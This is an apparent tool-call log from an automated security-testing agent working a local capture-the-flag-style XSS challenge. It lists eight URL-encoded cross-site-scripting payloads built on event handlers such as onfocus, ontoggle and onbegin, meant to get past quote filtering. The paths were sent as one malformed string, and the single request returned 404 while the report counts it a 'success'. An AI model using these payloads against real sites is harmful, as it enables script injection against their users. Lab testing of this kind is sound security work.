# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: bypass_xss_quotes_events
- **Call ID**: 3KXZgGiCh4nfwGuHoIsiG0NoPou

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32791
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: \n/page?name=%3Cinput%20onfocus%3Dalert(%22XSS%22)%20autofocus%3E\n/page?name=%3Cmarquee%20onstart%3Dalert(%22XSS%22)%3E\n/page?name=%3Cdetails%20open%20ontoggle%3Dalert(%22XSS%22)%3E\n/page?name=%3Cinput%20onfocus%3Dalert(%60XSS%60)%20autofocus%3E\n/page?name=%3Csvg%3E%3Canimate%20onbegin%3Dalert(%60XSS%60)%3E%3C/svg%3E\n/page?name=%3Cvideo%3E%3Csource%20onbegin%3Dalert(%22XSS%22)%3E%3C/video%3E\n/page?name=%3Cbody%20onanimationstart%3Dalert(%22XSS%22)%3E%3C/body%3E\n/page?name=%3Ctextarea%20onfocus%3Dalert(%22XSS%22)%20autofocus%3E\n
redirect-times: 0
regexp-match: Sorry you can't use|flag|success|XSS|Let the game
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/page?name=%3Cinput%20onfocus%3Dalert(%22XSS%22)%20autofocus%3E\n/page?name=%3Cmarquee%20onstart%3Dalert(%22XSS%22)%3E\n/page?name=%3Cdetails%20open%20ontoggle%3Dalert(%22XSS%22)%3E\n/page?name=%3Cinput%20onfocus%3Dalert(%60XSS%60)%20autofocus%3E\n/page?name=%3Csvg%3E%3Canimate%20onbegin%3Dalert(%60XSS%60)%3E%3C/svg%3E\n/page?name=%3Cvideo%3E%3Csource%20onbegin%3Dalert(%22XSS%22)%3E%3C/video%3E\n/page?name=%3Cbody%20onanimationstart%3Dalert(%22XSS%22)%3E%3C/body%3E\n/page?name=%3Ctextarea%20onfocus%3Dalert(%22XSS%22)%20autofocus%3E\n -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1427053602.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/page?name=%3Cinput%20onfocus%3Dalert(%22XSS%22)%20autofocus%3E\n/page?name=%3Cmarquee%20onstart%3Dalert(%22XSS%22)%3E\n/page?name=%3Cdetails%20open%20ontoggle%3Dalert(%22XSS%22)%3E\n/page?name=%3Cinput%20onfocus%3Dalert(%60XSS%60)%20autofocus%3E\n/page?name=%3Csvg%3E%3Canimate%20onbegin%3Dalert(%60XSS%60)%3E%3C/svg%3E\n/page?name=%3Cvideo%3E%3Csource%20onbegin%3Dalert(%22XSS%22)%3E%3C/video%3E\n/page?name=%3Cbody%20onanimationstart%3Dalert(%22XSS%22)%3E%3C/body%3E\n/page?name=%3Ctextarea%20onfocus%3Dalert(%22XSS%22)%20autofocus%3E\n
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:06:23 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/page?name=%3Cinput%20onfocus%3Dalert(%22XS...   404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
